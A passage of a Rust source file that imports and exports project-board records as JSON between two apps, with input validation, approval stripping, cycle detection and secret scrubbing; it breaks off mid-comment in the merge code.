//! File: claude-rust/core/src/develop_import.rs
//! Purpose: records of a Develop project out of and into JSON that another program reads and writes.
//!          `boardImport` ([`import`]) reads `develop-export/v1`, the text the P2P-AI IDE's Agent workspace copies with
//!          "Share with NEXUS Develop" (G-20, 2026-12-08). [`export_v2`] and [`merge`] are `develop-export/v2`
//!          (FQK-42), the board.json of a hand-off folder (crate::handoff). Ids keep their 16 hex characters, so a
//!          record named in one app is the same record in the other. Format: docs/files/nexus-handoff-format.md.
//! Inputs: a parsed JSON document (untrusted: anyone may have edited it) and the person's choices. Outputs: the changed
//!         board with counts, or a JSON document for the hand-off folder.
//! Trust boundary: text from another app into the board, which later reaches model prompts and check commands.
//! Security:
//!  - Person only: `boardImport` is in develop.rs PERSON_ONLY, and only crate::handoff calls [`merge`] (NIST AC-6).
//!  - Approvals and check results never travel, in either direction. A check whose command or folder changes loses its
//!    approval and last run (CWE-345, NIST AC-6).
//!  - Every known field goes through the validators of the hand-made actions (CWE-20, CWE-22, CWE-117, CWE-1007).
//!    Unknown fields are bounded in size and depth (CWE-400) and never shown to a model.
//!  - "done" arrives as "review", unless the same work is already done here: done needs a passing approved check on
//!    this computer.
//!  - All or nothing: the import works on a copy. Record counts are capped (CWE-400), and ids of another project are
//!    refused (CWE-639).
//!  - v2 only: a record that differs from the one here stays as it is until the person picks a version, a deletion
//!    waits for the person's yes, and no imported record counts as the person's own (CWE-345, OWASP LLM01).
//!  - The v2 export hides known shapes of secrets, folders, names and addresses (crate::handoff::Scrub, CWE-200).
//!
//! Dependencies: serde_json only (already used by develop.rs).

use std::collections::{BTreeSet, HashMap, HashSet};

use serde::Serialize;
use serde_json::{json, Map, Value};

use crate::develop::{
    argv_field, bad, bump, check_workdir, checklist_field, id_list, is_forbidden_char, is_id, log, next_order,
    note_format, number, one_of, opt_id, pick, priority_field, project_exists, text, timeout_field, url_list, url_ok,
    Actor, Board, Check, Item, Note, DEFAULT_CHECK_SECS, ITEM_KINDS, ITEM_STATES, MAX_ARG, MAX_BODY, MAX_CHECKS,
    MAX_DETAIL, MAX_ITEMS, MAX_NOTES, MAX_TITLE, NOTE_KINDS, R,
};
use crate::handoff::Scrub;

/// The export format `boardImport` reads.
pub const IMPORT_SCHEMA: &str = "develop-export/v1";
/// The format of the board in a hand-off folder.
pub const EXPORT_SCHEMA: &str = "develop-export/v2";
/// Most records one document may carry, deletions included.
pub const MAX_IMPORT_RECORDS: usize = 2_000;
/// Note kinds a v1 import may create (artifacts have their own flow).
const IMPORT_NOTE_KINDS: [&str; 3] = ["brainstorm", "research", "credits"];

/// Reads the list `key` of the export (missing = empty), bounded.
fn records<'a>(p: &'a Value, key: &str) -> R<&'a [Value]> {
    match p.get(key) {
        None | Some(Value::Null) => Ok(&[]),
        Some(Value::Array(a)) if a.len() <= MAX_IMPORT_RECORDS => Ok(a.as_slice()),
        _ => Err(format!("{key} must be a list of at most {MAX_IMPORT_RECORDS} records.")),
    }
}

/// The record's id: `prefix_` plus 16 lowercase hex (CWE-20).
fn record_id(r: &Value, prefix: &str) -> R<String> {
    match r.get("id").and_then(Value::as_str) {
        Some(s) if is_id(s) && s.starts_with(prefix) && s.as_bytes()[2] == b'_' => Ok(s.to_string()),
        _ => Err(format!("A record id is not {prefix}_ followed by 16 hex characters.")),
    }
}

/// A timestamp in milliseconds from the export, or `now` when missing, negative or in the future.
fn stamp(r: &Value, key: &str, now: f64) -> f64 {
    match r.get(key).and_then(Value::as_f64) {
        Some(t) if t.is_finite() && t > 0.0 && t <= now => t,
        _ => now,
    }
}

/// The record's author, `person` or `model` (anything else is refused).
fn author(r: &Value) -> R<String> {
    one_of(r.get("author"), "author", &["person", "model"], Some("person"))
}

/// Where imported text came from: "imported file (name, 2026-12-26)".
/// Security: only plain characters of the name stay, so a file name cannot carry a sentence into a prompt (CWE-117).
pub fn origin(name: &str, now: f64) -> String {
    let plain = |c: &char| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_');
    let name: String = name.chars().filter(plain).take(80).collect();
    format!("imported file ({name}, {})", crate::usage::utc_date((now / 1000.0) as u64))
}

/// Imports a `develop-export/v1` document into one project (the `boardImport` action, person only).
///
/// The result is the one this action has had since G-20. New since FQK-42: the revision goes up, the origin says that
/// the text came from a file, and a deletion record of an id that comes back is dropped.
/// @param p the export itself (`schema`, `items`, `checks`, `notes`), optionally with a top-level `projectId` that
///          retargets every record to that project; otherwise all records must name the same existing project.
/// @returns `{ projectId, from, added: {items, checks, notes}, updated: {...}, approvalsCleared, doneToReview }`.
/// Errors: the first invalid record, in which case nothing changes.
/// Security: see the module header.
pub fn import(b: &mut Board, p: &Value, now: f64) -> R<Value> {
    match p.get("schema").and_then(Value::as_str) {
        Some(IMPORT_SCHEMA) => {}
        Some(EXPORT_SCHEMA) => {
            return Err(bad("This is the board of a hand-off folder. Open the IDE / ADE tab and choose \"Take a folder in\" there."))
        }
        _ => return Err(bad("This is not a develop-export/v1 document.")),
    }
    let from = text(p.get("from"), "from", 40, false, false)?;
    let (items_in, checks_in, notes_in) = (records(p, "items")?, records(p, "checks")?, records(p, "notes")?);
    if items_in.len() + checks_in.len() + notes_in.len() > MAX_IMPORT_RECORDS {
        return Err(format!("At most {MAX_IMPORT_RECORDS} records in one import."));
    }
    // The target project: the person's choice, or the one every record names.
    let project_id = match p.get("projectId") {
        Some(Value::String(s)) => s.clone(),
        _ => {
            let first = items_in
                .iter()
                .chain(checks_in)
                .chain(notes_in)
                .find_map(|r| r.get("projectId").and_then(Value::as_str))
                .unwrap_or_default()
                .to_string();
            let all_same = items_in
                .iter()
                .chain(checks_in)
                .chain(notes_in)
                .all(|r| r.get("projectId").and_then(Value::as_str) == Some(first.as_str()));
            if !all_same {
                return Err(bad("The records name different projects; pick the project to import into."));
            }
            first
        }
    };
    if !(is_id(&project_id) && project_id.starts_with("pj_")) {
        return Err(bad("projectId must be pj_ followed by 16 hex characters."));
    }
    project_exists(b, &project_id)?;

    // SECURITY: all-or-nothing — work on a copy, swap only when every record passed (CWE-20).
    let mut s = b.clone();
    let origin = origin("pasted-text", now);
    let mut added = [0usize; 3];
    let mut updated = [0usize; 3];
    let mut approvals_cleared = 0usize;
    let mut done_to_review = 0usize;

    // Checks first, so items can link them.
    for r in checks_in {
        let id = record_id(r, "ck")?;
        let name = text(r.get("name"), "check name", MAX_TITLE, false, true)?;
        let argv = argv_field(r)?;
        let workdir = check_workdir(&text(r.get("workdir"), "workdir", 512, false, false)?)?;
        let timeout = timeout_field(r, DEFAULT_CHECK_SECS)?;
        let source = one_of(r.get("source"), "source", &["person", "model", "github-actions"], Some("person"))?;
        // SECURITY: r["approvedDigest"] and r["lastRun"] are never read (approvals do not travel, CWE-345).
        if let Some(c) = s.checks.iter_mut().find(|c| c.id == id) {
            if c.project_id != project_id {
                return Err(format!("{id} belongs to another project."));
            }
            if c.argv != argv || c.workdir != workdir {
                if c.approved_digest.is_some() || c.last_run.is_some() {
                    approvals_cleared += 1;
                }
                c.argv = argv;
                c.workdir = workdir;
                c.approved_digest = None;
                c.last_run = None;
            }
            c.name = name;
            c.timeout_secs = timeout;
            c.updated_at = now;
            c.origin = origin.clone();
            bump(&mut c.rev);
            updated[1] += 1;
        } else {
            if s.checks.len() >= MAX_CHECKS {
                return Err(format!("At most {MAX_CHECKS} checks."));
            }
            s.checks.push(Check {
                id,
                project_id: project_id.clone(),
                name,
                argv,
                workdir,
                timeout_secs: timeout,
                source,
                approved_digest: None,
                last_run: None,
                rev: 1,
                origin: origin.clone(),
                held_fields: Map::new(),
                created_at: stamp(r, "createdAt", now),
                updated_at: now,
            });
            added[1] += 1;
        }
    }

    for r in items_in {
        let id = record_id(r, "it")?;
        let kind = one_of(r.get("kind"), "kind", &ITEM_KINDS, Some("todo"))?;
        let title = text(r.get("title"), "title", MAX_TITLE, false, true)?;
        let detail = text(r.get("detail"), "detail", MAX_DETAIL, true, false)?;
        let mut state = one_of(r.get("state"), "state", &ITEM_STATES, Some("queued"))?;
        let priority = priority_field(r, 1)?;
        let check_ids = match r.get("checkIds") {
            None | Some(Value::Null) => Vec::new(),
            Some(Value::Array(a)) if a.len() <= crate::develop::MAX_LIST => {
                let mut out: Vec<String> = Vec::new();
                for v in a {
                    let cid = v.as_str().unwrap_or_default();
                    if !(is_id(cid) && cid.starts_with("ck_"))
                        || !s.checks.iter().any(|c| c.id == cid && c.project_id == project_id)
                    {
                        return Err(format!("{id} links a check that is not in this project."));
                    }
                    if !out.iter().any(|x| x == cid) {
                        out.push(cid.to_string());
                    }
                }
                out
            }
            _ => return Err(bad("checkIds must be a list of check ids.")),
        };
        let existing = s.items.iter().position(|i| i.id == id);
        // SECURITY: "done" needs a passing approved check here; an imported done goes to review (evidence rule).
        let already_done = existing.is_some_and(|k| s.items[k].state == "done");
        if state == "done" && !already_done {
            state = "review".into();
            done_to_review += 1;
        }
        if let Some(k) = existing {
            if s.items[k].project_id != project_id {
                return Err(format!("{id} belongs to another project."));
            }
            let order = if s.items[k].state == state { s.items[k].order } else { next_order(&s, &project_id, &state) };
            let it = &mut s.items[k];
            it.kind = kind;
            it.title = title;
            it.detail = detail;
            it.state = state;
            it.order = order;
            it.priority = priority;
            it.check_ids = check_ids;
            it.updated_at = now;
            it.origin = origin.clone();
            bump(&mut it.rev);
            updated[0] += 1;
        } else {
            if s.items.len() >= MAX_ITEMS {
                return Err(format!("At most {MAX_ITEMS} items."));
            }
            let order = next_order(&s, &project_id, &state);
            s.items.push(Item {
                id,
                project_id: project_id.clone(),
                kind,
                title,
                detail,
                state,
                priority,
                order,
                parent_id: None,
                depends_on: Vec::new(),
                thread_ids: Vec::new(),
                check_ids,
                checklist: Vec::new(),
                milestone: String::new(),
                author: author(r)?,
                rev: 1,
                origin: origin.clone(),
                held_fields: Map::new(),
                created_at: stamp(r, "createdAt", now),
                updated_at: now,
            });
            added[0] += 1;
        }
    }

    for r in notes_in {
        let id = record_id(r, "nt")?;
        let kind = one_of(r.get("kind"), "note kind", &IMPORT_NOTE_KINDS, Some("brainstorm"))?;
        let title = text(r.get("title"), "note title", MAX_TITLE, false, true)?;
        let body = text(r.get("body"), "note body", MAX_BODY, true, false)?;
        // The IDE sends "" for plain notes; any other value must be one of the Develop formats.
        let format = match r.get("format").and_then(Value::as_str) {
            None | Some("") => String::new(),
            Some(_) => note_format(r)?.unwrap_or_default(),
        };
        if let Some(n) = s.notes.iter_mut().find(|n| n.id == id) {
            if n.project_id != project_id {
                return Err(format!("{id} belongs to another project."));
            }
            n.kind = kind;
            n.title = title;
            n.body = body;
            n.format = format;
            n.updated_at = now;
            n.origin = origin.clone();
            bump(&mut n.rev);
            updated[2] += 1;
        } else {
            if s.notes.len() >= MAX_NOTES {
                return Err(format!("At most {MAX_NOTES} notes."));
            }
            s.notes.push(Note {
                id,
                project_id: project_id.clone(),
                kind,
                title,
                body,
                sources: Vec::new(),
                thread_id: None,
                format,
                author: author(r)?,
                rev: 1,
                origin: origin.clone(),
                held_fields: Map::new(),
                created_at: stamp(r, "createdAt", now),
                updated_at: now,
            });
            added[2] += 1;
        }
    }
    let here: HashSet<&String> = (s.items.iter().map(|x| &x.id))
        .chain(s.checks.iter().map(|x| &x.id))
        .chain(s.notes.iter().map(|x| &x.id))
        .collect();
    s.tombstones.retain(|t| !here.contains(&t.id));
    crate::develop::validate_board(&s)?;
    log(
        &mut s,
        Actor::Person,
        now,
        format!(
            "Imported from {}: {} items, {} checks, {} notes added; {} updated; approvals not imported",
            if from.is_empty() { "another app" } else { from.as_str() },
            added[0],
            added[1],
            added[2],
            updated.iter().sum::<usize>()
        ),
    );
    *b = s;
    Ok(json!({
        "projectId": project_id,
        "from": from,
        "added": { "items": added[0], "checks": added[1], "notes": added[2] },
        "updated": { "items": updated[0], "checks": updated[1], "notes": updated[2] },
        "approvalsCleared": approvals_cleared,
        "doneToReview": done_to_review,
    }))
}

// ---------------------------------------------------------------------------------------------------------------
// develop-export/v2: the board of a hand-off folder (FQK-42, FQK-6).
// ---------------------------------------------------------------------------------------------------------------

/// Most deletion records in one export, newest first. They matter only until the other side has seen them.
const MAX_EXPORT_TOMBSTONES: usize = 300;
/// Largest and deepest set of unknown fields kept with one record (CWE-400).
const MAX_HELD_BYTES: usize = 64 * 1024;
const MAX_HELD_DEPTH: usize = 8;
/// Largest revision read from a file, so that later edits here can still count up.
const MAX_REV: u64 = 1 << 40;
/// Fields that say when, where and by whom, not what. A difference only there is no difference.
const BOOKKEEPING: [&str; 8] = ["id", "projectId", "order", "author", "source", "rev", "createdAt", "updatedAt"];
/// Known fields that hold an id, a number or a word of a closed list, so no free text.
const FIXED: [&str; 10] = [
    "kind", "state", "priority", "parentId", "dependsOn", "threadIds", "threadId", "checkIds", "timeoutSecs", "format",
];
/// Never written, and dropped when a file has them.
/// SECURITY: approvals and results are valid only on the computer where they were made (CWE-345), and an origin in the
/// file is a claim of the file.
const NEVER: [&str; 5] = ["approvedDigest", "lastRun", "approved", "passed", "origin"];

/// Whether a field of this kind of record only says when, where and by whom.
fn is_bookkeeping<T: Record>(key: &str) -> bool {
    T::FIELDS.contains(&key) && BOOKKEEPING.contains(&key)
}

/// Whether a field may hold free text: what the export cleans and what the person is shown before an import.
/// SECURITY: asked for each kind of record. `source` is a known word on a check, but on an item it is a field of another
/// program and can hold anything (CWE-200).
fn is_free_text<T: Record>(key: &str) -> bool {
    !T::FIELDS.contains(&key) || !(BOOKKEEPING.contains(&key) || FIXED.contains(&key))
}

/// Empty text, list and object, `null` and a missing field all mean "nothing".
fn is_blank(v: Option<&Value>) -> bool {
    match v {
        None | Some(Value::Null) => true,
        Some(Value::String(s)) => s.is_empty(),
        Some(Value::Array(a)) => a.is_empty(),
        Some(Value::Object(m)) => m.is_empty(),
        Some(_) => false,
    }
}

/// Checks the fields that are kept for another program: size, depth, and no control or bidi characters (CWE-400,
/// CWE-117, CWE-1007). Also run on every board that is read from disk.
pub(crate) fn check_held(held: &Map<String, Value>) -> R<()> {
    fn fine(v: &Value, depth: usize) -> bool {
        match v {
            Value::String(s) => !s.chars().any(|c| is_forbidden_char(c, true)),
            Value::Array(a) => depth > 0 && a.iter().all(|x| fine(x, depth - 1)),
            Value::Object(m) => depth > 0 && all_fine(m, depth - 1),
            _ => true,
        }
    }
    fn all_fine(m: &Map<String, Value>, depth: usize) -> bool {
        m.iter().all(|(k, v)| !k.chars().any(|c| is_forbidden_char(c, false)) && fine(v, depth))
    }
    if held.is_empty() {
        return Ok(());
    }
    if !all_fine(held, MAX_HELD_DEPTH) {
        return Err(bad("A field of another program is nested too deeply or holds characters that are not allowed."));
    }
    if serde_json::to_vec(held).map_or(true, |v| v.len() > MAX_HELD_BYTES) {
        return Err(bad("The fields of another program are too large."));
    }
    Ok(())
}

const CIRCLE: &str = "The items of the file depend on each other, or contain each other, in a circle.";

/// Where the records of a file go.
pub struct Target<'a> {
    pub project: &'a str,
    /// Stamped on everything that is taken from the file, from [`origin`].
    pub origin: &'a str,
    pub now: f64,
}

/// What the person picked, by record id. A record that is not named stays as it is here.
#[derive(Clone, Debug, Default)]
pub struct Choices {
    /// Records to replace with the version of the file.
    pub incoming: BTreeSet<String>,
    /// Records to keep as they are here.
    pub local: BTreeSet<String>,
    /// Records whose deletion the person confirmed.
    pub delete: BTreeSet<String>,
}

/// What [`merge`] did, or would do. The three numbers are items, checks and notes.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Report {
    pub added: [usize; 3],
    pub updated: [usize; 3],
    pub deleted: usize,
    /// Differs, and the person keeps the version here.
    pub kept: usize,
    pub same: usize,
    /// Deleted here after the version in the file was made, so it stays deleted.
    pub stay_deleted: usize,
    /// Deleted in the file, but edited here since, so it stays.
    pub newer_here: usize,
    pub done_to_review: usize,
    pub approvals_cleared: usize,
    /// `{id, kind, title, local, incoming}`: differs, and nobody has picked yet. The record is as before.
    pub conflicts: Vec<Value>,
    /// `{id, kind, title, rev}`: deleted in the file and not confirmed yet. The record is still here.
    pub deletions: Vec<Value>,
    /// Every text the file would bring: where it goes, and the text.
    pub texts: Vec<(String, String)>,
}

/// The ids a link may point to, and those that are gone. Thread links are not looked at: they are bare ids that lead
/// nowhere on another computer.
#[derive(Default)]
struct Links {
    known: HashSet<String>,
    gone: HashSet<String>,
}

impl Links {
    /// Drops links to deleted records.
    /// @errors a link to a record that is neither in this project nor in the file (CWE-639).
    fn keep(&self, links: &mut Vec<String>) -> R<()> {
        links.retain(|x| !self.gone.contains(x));
        match links.iter().all(|x| self.known.contains(x)) {
            true => Ok(()),
            false => Err(bad("links a record that is neither in this project nor in the file.")),
        }
    }
}

/// What the export and the import need to know about items, checks and notes.
trait Record: Serialize + Sized {
    const KIND: &'static str;
    const PREFIX: &'static str;
    /// Place in the counts of a [`Report`].
    const AT: usize;
    /// The fields of the format. Everything else in a record belongs to another program.
    const FIELDS: &'static [&'static str];
    fn list(b: &mut Board) -> &mut Vec<Self>;
    fn id(&self) -> &str;
    fn project(&self) -> &str;
    fn title(&self) -> &str;
    fn rev(&mut self) -> &mut u64;
    fn held(&self) -> &Map<String, Value>;
    /// Reads a record of a file. Every field goes through the validators of the hand-made actions.
    fn read(r: &Value, to: &Target) -> R<Self>;
    /// Makes a record from a file fit this board: links, and what may not arrive as it is.
    /// @returns true when a "done" became "review".
    fn fit(&mut self, _old: Option<&Self>, _links: &Links) -> R<bool> {
        Ok(false)
    }
    /// Takes over what a replaced record keeps: when it was made, and the higher revision.
    fn carry(&mut self, old: &Self, now: f64);
}

/// The accessors of [`Record`], which are the same for all three kinds.
macro_rules! accessors {
    ($list:ident, $title:ident) => {
        fn list(b: &mut Board) -> &mut Vec<Self> {
            &mut b.$list
        }
        fn id(&self) -> &str {
            &self.id
        }
        fn project(&self) -> &str {
            &self.project_id
        }
        fn title(&self) -> &str {
            &self.$title
        }
        fn rev(&mut self) -> &mut u64 {
            &mut self.rev
        }
        fn held(&self) -> &Map<String, Value> {
            &self.held_fields
        }
        fn carry(&mut self, old: &Self, now: f64) {
            self.rev = self.rev.max(old.rev);
            self.created_at = old.created_at;
            self.updated_at = now;
        }
    };
}

/// Everything in a record of the file that the format does not know, for [`check_held`] and the way back.
fn unknown_fields(r: &Value, known: &[&str]) -> R<Map<String, Value>> {
    let mut held = r.as_object().cloned().unwrap_or_default();
    held.retain(|k, _| !known.contains(&k.as_str()) && !NEVER.contains(&k.as_str()));
    // The IDE writes an empty `heldFields` on every record.
    if is_blank(held.get("heldFields")) {
        held.shift_remove("heldFields");
    }
    check_held(&held)?;
    Ok(held)
}

/// SECURITY: a file cannot say that the person wrote something (CWE-345, OWASP LLM01).
fn file_author(r: &Value) -> String {
    if r.get("author") == Some(&json!("model")) { "model" } else { "imported" }.into()
}

fn file_rev(r: &Value) -> u64 {
    r.get("rev").and_then(Value::as_u64).unwrap_or(1).clamp(1, MAX_REV)
}

impl Record for Item {
    const KIND: &'static str = "item";
    const PREFIX: &'static str = "it";
    const AT: usize = 0;
    const FIELDS: &'static [&'static str] = &[
        "id", "projectId", "kind", "title", "detail", "state", "priority", "order", "parentId", "dependsOn", "threadIds",
        "checkIds", "checklist", "milestone", "author", "rev", "createdAt", "updatedAt",
    ];
    accessors!(items, title);

    fn read(r: &Value, to: &Target) -> R<Item> {
        Ok(Item {
            id: record_id(r, "it")?,
            project_id: to.project.into(),
            kind: one_of(r.get("kind"), "kind", &ITEM_KINDS, Some("todo"))?,
            title: text(r.get("title"), "title", MAX_TITLE, false, true)?,
            detail: text(r.get("detail"), "detail", MAX_DETAIL, true, false)?,
            state: one_of(r.get("state"), "state", &ITEM_STATES, Some("queued"))?,
            priority: priority_field(r, 1)?,
            order: number(r, "order", -1e12, 1e12)?.unwrap_or(0.0),
            parent_id: opt_id(r, "parentId")?,
            depends_on: id_list(r, "dependsOn")?.unwrap_or_default(),
            thread_ids: id_list(r, "threadIds")?.unwrap_or_default(),
            check_ids: id_list(r, "checkIds")?.unwrap_or_default(),
            checklist: checklist_field(r)?.unwrap_or_default(),
            milestone: text(r.get("milestone"), "milestone", 120, false, false)?,
            author: file_author(r),
            rev: file_rev(r),
            origin: to.origin.into(),
            held_fields: unknown_fields(r, Self::FIELDS)?,
            created_at: stamp(r, "createdAt", to.now),
            updated_at: stamp(r, "updatedAt", to.now),
        })
    }

    fn fit(&mut self, old: Option<&Item>, links: &Links) -> R<bool> {
        links.keep(&mut self.check_ids)?;
        links.keep(&mut self.depends_on)?;
        let mut parent: Vec<String> = self.parent_id.take().into_iter().collect();
        links.keep(&mut parent)?;
        self.parent_id = parent.pop();
        // SECURITY: "done" needs proof on this computer. It stays only on work that is done here and not changed by
        // the file (FQK-8).
        let done_here = old.is_some_and(|o| {
            o.state == "done" && o.title == self.title && o.detail == self.detail && o.check_ids == self.check_ids
        });
        if self.state != "done" || done_here {
            return Ok(false);
        }
        self.state = "review".into();
        Ok(true)
    }
}

impl Record for Check {
    const KIND: &'static str = "check";
    const PREFIX: &'static str = "ck";
    const AT: usize = 1;
    const FIELDS: &'static [&'static str] = &[
        "id", "projectId", "name", "argv", "workdir", "timeoutSecs", "source", "author", "rev", "createdAt", "updatedAt",
    ];
    accessors!(checks, name);

    fn read(r: &Value, to: &Target) -> R<Check> {
        let sources = ["person", "model", "github-actions", "imported"];
        let source = one_of(r.get("source"), "source", &sources, Some("imported"))?;
        Ok(Check {
            id: record_id(r, "ck")?,
            project_id: to.project.into(),
            name: text(r.get("name"), "check name", MAX_TITLE, false, true)?,
            argv: argv_field(r)?,
            workdir: check_workdir(&text(r.get("workdir"), "workdir", 512, false, false)?)?,
            timeout_secs: timeout_field(r, DEFAULT_CHECK_SECS)?,
            // SECURITY: a file cannot say that the person wrote a command (CWE-345).
            source: if source == "person" { "imported".into() } else { source },
            // SECURITY: the person approves the command again on this computer.
            approved_digest: None,
            last_run: None,
            rev: file_rev(r),
            origin: to.origin.into(),
            held_fields: unknown_fields(r, Self::FIELDS)?,
            created_at: stamp(r, "createdAt", to.now),
            updated_at: stamp(r, "updatedAt", to.now),
        })
    }
}

impl Record for Note {
    const KIND: &'static str = "note";
    const PREFIX: &'static str = "nt";
    const AT: usize = 2;
    const FIELDS: &'static [&'static str] = &[
        "id", "projectId", "kind", "title", "body", "sources", "threadId", "format", "author", "rev", "createdAt",
        "updatedAt",
    ];
    accessors!(notes, title);

    fn read(r: &Value, to: &Target) -> R<Note> {
        Ok(Note {
            id: record_id(r, "nt")?,
            project_id: to.project.into(),
            kind: one_of(r.get("kind"), "note kind", &NOTE_KINDS, Some("brainstorm"))?,
            title: text(r.get("title"), "note title", MAX_TITLE, false, true)?,
            body: text(r.get("body"), "note body", MAX_BODY, true, false)?,
            sources: url_list(r, "sources")?.unwrap_or_default(),
            thread_id: opt_id(r, "threadId")?,
            format: if is_blank(r.get("format")) { String::new() } else { note_format(r)?.unwrap_or_default() },
            author: file_author(r),
            rev: file_rev(r),
            origin: to.origin.into(),
            held_fields: unknown_fields(r, Self::FIELDS)?,
            created_at: stamp(r, "createdAt", to.now),
            updated_at: stamp(r, "updatedAt", to.now),
        })
    }
}

/// A record as the format writes it: its known fields, then the kept fields of the other program as they came.
fn wire<T: Record>(r: &T) -> Map<String, Value> {
    let all = serde_json::to_value(r).unwrap_or_default();
    let mut m = pick(&all, T::FIELDS).as_object().cloned().unwrap_or_default();
    if m.get("rev") == Some(&json!(0)) {
        m.insert("rev".into(), json!(1));
    }
    for (k, v) in r.held() {
        m.entry(k.clone()).or_insert_with(|| v.clone());
    }
    m
}

/// Turns records of this board into what a file may hold.
struct Outgoing<'a> {
    scrub: &'a mut Scrub,
    /// The items and checks of the project. Links to anything else are left out, so that every file reads back.
    ids: HashSet<&'a str>,
}

impl<'a> Outgoing<'a> {
    fn new(b: &'a Board, project: &str, scrub: &'a mut Scrub) -> Outgoing<'a> {
        let items = b.items.iter().filter(|x| x.project_id == project).map(|x| x.id.as_str());
        let checks = b.checks.iter().filter(|x| x.project_id == project).map(|x| x.id.as_str());
        Outgoing { scrub, ids: items.chain(checks).collect() }
    }

    /// Hides secrets, folders and names in a record, and makes sure that the result still reads back: a hidden word
    /// can make a text longer, break a web link or make a folder name invalid.
    fn record<T: Record>(&mut self, m: &Map<String, Value>) -> Map<String, Value> {
        let cut = |v: &mut Value, max: usize| {
            if let Value::String(s) = v {
                if s.chars().count() > max {
                    *s = s.chars().take(max).collect();
                }
            }
        };
        let here = |v: &Value, kind: &str| v.as_str().is_some_and(|id| id.starts_with(kind) && self.ids.contains(id));
        let mut out = Map::new();
        for (key, v) in m {
            let mut v = v.clone();
            if !T::FIELDS.contains(&key.as_str()) {
                // A field of another program is only cleaned, together with its name: `{"dbPassword": "x"}` looks like
                // a secret only as a pair.
                let mut pair = Map::from_iter([(key.clone(), v)]);
                self.scrub.fields(&mut pair);
                out.extend(pair);
                continue;
            }
            if is_free_text::<T>(key) {
                self.scrub.value(&mut v);
            }
            match key.as_str() {
                "title" | "name" => cut(&mut v, MAX_TITLE),
                "milestone" => cut(&mut v, 120),
                "detail" => cut(&mut v, MAX_DETAIL),
                "body" => cut(&mut v, MAX_BODY),
                "argv" => v.as_array_mut().into_iter().flatten().for_each(|w| cut(w, MAX_ARG)),
                "checklist" => v.as_array_mut().into_iter().flatten().for_each(|l| cut(&mut l["text"], MAX_TITLE)),
                "sources" => {
                    if let Value::Array(a) = &mut v {
                        a.retain(|u| u.as_str().is_some_and(url_ok));
                    }
                }
                "dependsOn" | "checkIds" => {
                    let kind = if key == "checkIds" { "ck_" } else { "it_" };
                    if let Value::Array(a) = &mut v {
                        a.retain(|x| here(x, kind));
                    }
                }
                "parentId" if !here(&v, "it_") => v = Value::Null,
                // An empty folder would mean the project folder, so the command would run somewhere else.
                "workdir" if v != m[key] && check_workdir(v.as_str().unwrap_or("..")).is_err() => {
                    v = json!("hidden-folder");
                }
                _ => {}
            }
            out.insert(key.clone(), v);
        }
        out
    }

    fn all<T: Record>(&mut self, list: &[T], project: &str) -> Vec<Value> {
        let mine = list.iter().filter(|r| r.project() == project);
        mine.map(|r| Value::Object(self.record::<T>(&wire(r)))).collect()
    }
}

/// One project as a `develop-export/v2` document.
/// @param scrub what hides secrets, folders and names. Its counts say how often, for the preview.
/// @returns `{schema, from, projectId, items, checks, notes, tombstones}`.
/// Security: approvals, check results, instructions, threads, credits, routing and the activity list are not in it.
/// Thread links are bare ids. Deletion records have no title.
pub fn export_v2(b: &Board, project: &str, scrub: &mut Scrub) -> R<Value> {
    project_exists(b, project)?;
    let mut out = Outgoing::new(b, project, scrub);
    let gone: Vec<Value> = (b.tombstones.iter().rev())
        .filter(|t| t.project_id == project)
        .take(MAX_EXPORT_TOMBSTONES)
        .map(|t| serde_json::to_value(t).unwrap_or_default())
        .collect();
    Ok(json!({
        "schema": EXPORT_SCHEMA,
        "from": "nexus-develop",
        "projectId": project,
        "items": out.all(&b.items, project),
        "checks": out.all(&b.checks, project),
        "notes": out.all(&b.notes, project),
        "tombstones": gone,
    }))
}

/// A field value as readable text.
fn readable(key: &str, v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        // A command stays a list, so that it is clear where a word ends.
        Value::Array(a) if key != "argv" => {
            let line = |x: &Value| match x.get("text").unwrap_or(x) {
                Value::String(s) => s.clone(),
                other => other.to_string(),
            };
            a.iter().map(line).collect::<Vec<_>>().join("\n")
        }
        v => v.to_string(),
    }
}

/// True when following the links leads back to a record (Kahn's algorithm, linear in records and links).
fn in_a_circle(links: &HashMap<&str, Vec<&str>>) -> bool {
    let mut waiting: HashMap<&str, usize> = links.keys().map(|k| (*k, 0)).collect();
    for to in links.values().flatten() {
        waiting.entry(*to).and_modify(|n| *n += 1);
    }
    let mut free: Vec<&str> = waiting.iter().filter(|(_, n)| **n == 0).map(|(k, _)| *k).collect();
    let mut seen = 0;
    while let Some(k) = free.pop() {
        seen += 1;
        for to in &links[k] {
            if let Some(n) = waiting.get_mut(to) {
                *n -= 1;
                if *n == 0 {
                    free.push(*to);
                }
            }
        }
    }
    seen < waiting.len()
}

/// Whether the items of a project depend on each other, or contain each other, in a circle.
fn has_circle(b: &Board, project: &str) -> bool {
    let mine = || b.items.iter().filter(|i| i.project_id == project);
    in_a_circle(&mine().map(|i| (i.id.as_str(), i.depends_on.iter().map(String::as_str).collect())).collect())
        || in_a_circle(&mine().map(|i| (i.id.as_str(), i.parent_id.as_deref().into_iter().collect())).collect())
}

/// The ids in a link field of a file, which is one id or a list.
fn words(v: &Value) -> Vec<&str> {
    match v {
        Value::Array(a) => a.iter().filter_map(Value::as_str).collect(),
        v => v.as_str().into_iter().collect(),
    }
}

/// Whether every link of an item in the file names the right kind of record. An item that waits for a note would never
/// have to wait, because only items can be open.
fn links_fit(item: &Value) -> bool {
    [("parentId", "it_"), ("dependsOn", "it_"), ("checkIds", "ck_")]
        .iter()
        .all(|(key, kind)| words(&item[*key]).iter().all(|id| id.starts_with(kind)))
}

/// The same question about the items as the file has them, so that such a file is refused before anything is picked.
fn file_has_circle(items: &[Value]) -> bool {
    ["dependsOn", "parentId"].iter().any(|key| {
        in_a_circle(&items.iter().filter_map(|r| Some((r["id"].as_str()?, words(&r[*key])))).collect())
    })
}

/// What to do with one record of the file.
enum Step<T> {
    /// Nothing, or nothing until the person picks.
    Leave,
    Add(T),
    /// The person took the version of the file.
    Replace { at: usize, new: T },
}

/// A merge in progress.
struct Merge<'a> {
    to: &'a Target<'a>,
    choices: &'a Choices,
    links: Links,
    /// For [`Merge::over`] only; what it hides is not counted anywhere.
    out: Outgoing<'a>,
    /// Items that were "done", here or in the file, and may not stay it. A set: two reasons are still one item.
    to_review: HashSet<String>,
    report: Report,
}

impl Merge<'_> {
    /// A record of the file laid over ours. A field the file does not have says nothing, so ours stays. A field that
